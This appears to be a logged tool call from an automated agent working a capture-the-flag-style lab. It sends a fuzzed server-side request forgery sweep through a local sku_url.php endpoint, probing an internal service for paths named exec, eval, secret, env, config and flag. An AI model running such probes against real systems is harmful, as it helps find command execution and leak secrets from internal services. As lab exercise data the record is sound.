# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"http://skumodel:4455{{params(p)}}"},"fuzztag":true,"identifier":"","max-body-size":160,"max-requests":28,"method":"POST","regexp-match":"flag\\{|\"status\"","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"p":["/sku_remote","/sku_function","/sku_call","/sku_exec","/sku_run","/sku_eval","/sku_command","/sku_read","/sku_file","/sku_files","/sku_download","/sku_upload","/sku_get","/sku_set","/sku_query","/sku_find","/sku_lookup","/sku_dump","/sku_debug","/sku_env","/sku_config","/sku_flag","/sku_secret","/sku_admin","/sku_batch","/sku_bulk","/sku_import","/sku_export"]}},"identifier":"sweep_sku_prefix_paths"}
```

